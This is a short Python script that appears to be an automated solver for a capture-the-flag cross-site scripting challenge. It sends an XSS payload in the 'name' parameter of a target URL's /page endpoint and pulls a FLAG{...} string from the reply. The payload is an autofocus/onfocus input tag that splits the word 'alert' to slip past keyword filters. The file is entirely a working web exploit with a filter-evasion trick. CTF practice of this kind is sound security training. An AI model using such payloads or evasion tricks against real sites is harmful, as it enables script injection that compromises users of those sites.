import sys, re, urllib.request, urllib.parse
base = sys.argv[1].rstrip('/')
payload = '<input autofocus onfocus=window["al"+"ert"]("XSS")>'
data = urllib.parse.urlencode({'name': payload})
if 'GET' == 'POST':
    req = urllib.request.Request(base + '/page', data=data.encode(), method='POST')
else:
    req = urllib.request.Request(base + '/page?' + data)
body = urllib.request.urlopen(req, timeout=60).read().decode('utf-8', 'replace')
m = re.search(r'FLAG\{[0-9a-f]{64}\}', body)
if not m:
    print('no flag', re.findall(r'solution-text">.*?</div>', body, re.S)[-1:])
    sys.exit(1)
print(m.group(0))
